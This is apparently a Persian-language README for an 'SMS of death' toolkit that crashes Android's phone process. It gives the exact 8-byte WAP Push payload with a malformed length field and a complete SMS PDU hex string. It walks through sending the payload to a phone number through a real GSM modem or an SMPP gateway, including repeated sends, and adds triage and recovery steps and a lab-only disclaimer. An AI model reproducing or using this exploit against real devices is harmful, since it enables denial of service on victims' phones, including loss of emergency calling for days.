این راهنما فرض می‌کند مخزن را کلون کرده‌ای و داخل پوشهٔ آن هستی. همهٔ ابزارها با python3 و javac اجرا می‌شوند و به هیچ کتابخانهٔ بیرونی نیاز ندارند جز pyserial که فقط برای مسیر مودم لازم است.

⚠ این بسته فقط برای محیط آزمایشگاهی است. فقط روی دستگاه و سیم‌کارتی تست کن که مالک آن هستی. مسئولیت هر استفادهٔ نادرست بر عهدهٔ خودت است و به این مخزن یا `mm1389m` ارتباطی ندارد.

۰. آماده‌سازی

    git clone https://github.com/mm1389m/sms-of-death.git
    cd sms-of-death

    python3 -c 'import sys;print(sys.version)'
    javac -version

مسیر مودم به pyserial نیاز دارد. یک محیط مجزا بساز تا به پایتون سیستمت دست نزنی:

    python3 -m venv ~/sodvenv
    ~/sodvenv/bin/pip install pyserial

از این به بعد هر دستوری که با `--port` کار می‌کند باید با `~/sodvenv/bin/python` صدا زده شود. بقیهٔ ابزارها با `python3` معمولی هم اجرا می‌شوند.

۱. اول بفهم چه چیزی ساخته‌ای

    python3 wap_push_payload.py

خروجی باید این باشد:

    bytes            01 06 88 80 80 80 00 BE (8)
    transaction_id   0x01
    pdu_type         0x06 push
    header_length    0x80000000 unsigned 2147483648
                     5 uintvar bytes
    as_java_int      -2147483648
    content_type     0x3E short-integer application/vnd.wap.mms-message
    old_decoder      NegativeArraySizeException -2147483648
    patched_decoder  RuntimeException caught, RESULT_SMS_GENERIC_ERROR

اگر as_java_int عدد منفی نشان نداد، این بسته روی نسخه‌ای از پایتون اجرا شده که رفتار متفاوتی دارد؛ متوقف شو و همان خروجی را بفرست.

۲. ببین چه مقادیری کشنده‌اند

    python3 wap_push_payload.py --sweep

جدول نشان می‌دهد مرز دقیقاً بیت علامت است:

    uintvar             signed  bytes                result
    0x00000000                0  010600BE             allocates 0 bytes
    ...
    0x7FFFFFFF       2147483647  010687FFFFFF7FBE     allocates 2147483647 bytes, OutOfMemoryError risk
    0x80000000      -2147483648  01068880808000BE     NegativeArraySizeException -2147483648

هر مقدار 0x80000000 و بالاتر طول منفی می‌دهد؛ هر چیزی کمتر از آن یک تخصیص بزرگ می‌دهد که در نزدیکی 0x7FFFFFFF خودش کشنده است.

می‌توانی هر طولی را دستی بسازی:

    python3 wap_push_payload.py -l 0x80000000
    python3 wap_push_payload.py -l 0xFFFFFFFF --hex

و هر محموله‌ای را دیکد کنی:

    python3 wap_push_payload.py --parse 01068880808000BE

۳. رفتار واقعی پارسر اندروید را روی همین ماشین ببین

    javac -d . SodRepro.java
    java -Xmx256m SodRepro

این همان زنجیرهٔ تبدیل را در یک JVM معمولی اجرا می‌کند و فریم‌های خطا را چاپ می‌کند:

    decode.vulnerable
      FATAL EXCEPTION: main
      Process: com.android.phone
      java.lang.NegativeArraySizeException: -2147483648
          at SodRepro.decodeVulnerable(SodRepro.java:57)
          at com.android.internal.telephony.WapPushOverSms.dispatchWapPdu
          at com.android.internal.telephony.InboundSmsHandler.processMessagePart

بخش queue.vulnerable سه بوت را مدل می‌کند و نشان می‌دهد رکورد در صف منتظر می‌ماند. بخش queue.patched نشان می‌دهد در اولین گذر پاک می‌شود. بخش boundary همان جدول مرحلهٔ ۲ را با نتیجهٔ واقعی JVM تأیید می‌کند.

توجه: این بازتولید در JVM است، نه روی اندروید. خط شماره با دستگاه واقعی یکی نیست و فقط برای نشان دادن نوع استثنا و محل آن معتبر است.

۴. پیامک واقعی بساز و ببین

    python3 sms_deliver.py --dry-run --to +989121234567

خروجی:

    destination     +989121234567
    wsp             01 06 88 80 80 80 00 BE (8 bytes)
    udh_port        2948 0x0B84
    tp_udl          15 octets
    tpdu            0041000C9189191232547600040F0605040B84242201068880808000BE
    cmgs_length     28
    roundtrip       ok

خط roundtrip ok مهم است: یعنی PDU ساخته‌شده توسط پارسر خود ابزار درست خوانده شد. اگر این خط نیامد، ادامه نده.

تغییر طول و پورت:

    python3 sms_deliver.py --dry-run --header-length 0xFFFFFFFF --to +15551234567
    python3 sms_deliver.py --dry-run --port-id 2949

برای دیکد هر PDU که از جای دیگری گرفته‌ای:

    python3 sms_deliver.py --parse 0041000C9189191232547600040F0605040B84242201068880808000BE

۵. ارسال با مودم واقعی

مودم را وصل کن و پورتش را پیدا کن:

    ls /dev/ttyUSB* /dev/ttyACM*
    sudo usermod -aG dialout $USER

بعد از خروج و ورود دوباره (تا گروه اعمال شود):

    ~/sodvenv/bin/python sms_deliver.py --port /dev/ttyUSB0 --to +989121234567 --count 1

اگر مودم جواب نداد، همین را با baud کمتر امتحان کن:

    ~/sodvenv/bin/python sms_deliver.py --port /dev/ttyUSB0 --baud 9600 --to +989121234567

خروجی موفق:

    modem           OK
    echo            OK
    pdu_mode        ok
    storage         AT+CPMS? ...
    signal          AT+CSQ ...
    [1] accepted    +CMGS: 12

خط +CMGS یعنی مودم پیام را به شبکه تحویل داد. اگر «rejected» دیدی، متن خطا را بخوان؛ معمولاً اعتبار سیم‌کارت یا مجوز ارسال پیامک است.

برای چند پیام:

    ~/sodvenv/bin/python sms_deliver.py --port /dev/ttyUSB0 --to +989121234567 --count 5 --delay 10

۶. مسیر SMSC

اگر به گیت‌وی SMPP دسترسی داری:

    python3 smpp_send.py --host 1.2.3.4 --port 2775 \
        --system-id YOURID --password YOURPW \
        --source 989120000000 --to 989121234567 --dry-run

اول با --dry-run ببین PDU درست ساخته می‌شود، بعد بدون آن بفرست:

    python3 smpp_send.py --host 1.2.3.4 --port 2775 \
        --system-id YOURID --password YOURPW \
        --source 989120000000 --to 989121234567

موفق:

    bind ok
    [1] status 0x00000000 ESME_ROK msg_id=...

اگر bind شکست خورد، کد خطا را بخوان: ESME_RINVPASWD یعنی رمز غلط، ESME_RINVSYSID یعنی شناسهٔ سیستم غلط، ESME_RBINDFAIL یعنی IP تو در لیست مجاز گیت‌وی نیست.

۷. کل زنجیره را یک‌جا تست کن

    PY=python3 ./verify.sh

این اسکریپت پایتون را از متغیر PY می‌خواند. اگر pyserial را در venv نصب کرده‌ای، همان را بده:

    PY=~/sodvenv/bin/python ./verify.sh

این اسکریپت هیچ پیامی به شبکه نمی‌فرستد. فقط ساخت محموله، اسکن مرزی، بازتولید JVM، ساخت PDU، و یک نشست SMPP با SMSC قلابی محلی روی 127.0.0.1:2779 را اجرا می‌کند.

برای دیدن SMSC قلابی به‌تنهایی در یک ترمینال:

    python3 fake_smsc.py --port 2775

و در ترمینال دوم:

    python3 smpp_send.py --host 127.0.0.1 --port 2775 --to 9891211234567

۸. بررسی و نجات دستگاه

با کابل USB و adb:

    adb devices

اگر دستگاه لیست شد:

    python3 sod_triage.py check

خروجی می‌گوید دستگاه چه نسخه و چه سطح پچی دارد و آیا در معرض است.

برای دیدن نشانهٔ اکسپلویت در لاگ:

    python3 sod_triage.py watch --seconds 120

نشانهٔ قطعی این خط است:

    java.lang.NegativeArraySizeException: -2147483648
        at ...WapPushOverSms.decodeWapPdu

برای پاک‌سازی رکورد مسموم، اول بدون تغییر ببین چه چیزی هست:

    python3 sod_triage.py recover

اگر رکوردی پیدا شد و دستگاه root بود:

    python3 sod_triage.py recover --apply

این فقط رکوردهایی را حذف می‌کند که دقیقاً همان هشت بایت را دارند. اگر بخواهی کل جدول raw را خالی کنی (خطرناک‌تر، پیام‌های معتبر هم می‌روند):

    python3 sod_triage.py recover --apply --all

بدون root، حذف انجام نمی‌شود و ابزار همین را می‌گوید. راه دیگر بوت در حالت recovery یا استفاده از build قابل‌دیباگ است.

۹. ترتیب پیشنهادی برای اولین بار

    ۱. python3 wap_push_payload.py
    ۲. python3 wap_push_payload.py --sweep
    ۳. javac -d . SodRepro.java && java SodRepro
    ۴. python3 sms_deliver.py --dry-run --to <شمارهٔ خودت>
    ۵. PY=python3 ./verify.sh
    ۶. فقط بعد از اینها سراغ مودم یا SMSC برو

مراحل ۱ تا ۵ روی هیچ دستگاهی اثر ندارند. مرحلهٔ ۶ تنها مرحله‌ای است که پیام واقعی می‌فرستد.

۱۰. عیب‌یابی

no AT response از مودم: پورت یا baud غلط است، یا مودم در حالت AT نیست. با minicom یا screen امتحان کن:
    screen /dev/ttyUSB0 115200
و AT بزن. اگر OK نداد، مشکل سیم/درایور است نه این ابزار.

Permission denied روی /dev/ttyUSB0: عضو گروه dialout نیستی. دستور مرحلهٔ ۵ را بزن و دوباره وارد شو.

pyserial required: با python3 سیستمی اجرا کرده‌ای. از ~/sodvenv/bin/python استفاده کن.

no row carries the PoC bytes: یا دستگاه پاک شده، یا جدول raw در دسترس نیست، یا پیام اصلاً نرسیده. با sod_triage.py recover بدون --apply ببین چه رکوردهایی وجود دارند.

roundtrip ok نیامد: یعنی PDU ساخته‌شده با پارسر نمی‌خواند. این نباید رخ بدهد؛ خروجی کامل را نگه دار.

۱۱. مرزهای واقعی این بسته

هیچ مسیری برای تزریق نرم‌افزاری به گوشی stock وجود ندارد. پورت ۲۹۴۸ باید از شبکه بیاید تا فریم‌ورک اندروید آن را ببیند. به همین دلیل فقط دو راه واقعی هست: مودم با سیم‌کارت، یا گیت‌وی SMPP. هر چیز دیگری شبیه‌سازی است.

fake_smsc.py یک SMSC قلابی است و هیچ احراز هویتی ندارد. برای تست ساختار PDU خوب است، برای هیچ چیز دیگری نه.

هیچ‌کدام از این ابزارها را روی شماره‌ای که مال خودت نیست اجرا نکن. این یک DoS است: تماس قطع می‌شود، از جمله تماس اضطراری، و دستگاه ممکن است روزها از کار بیفتد.
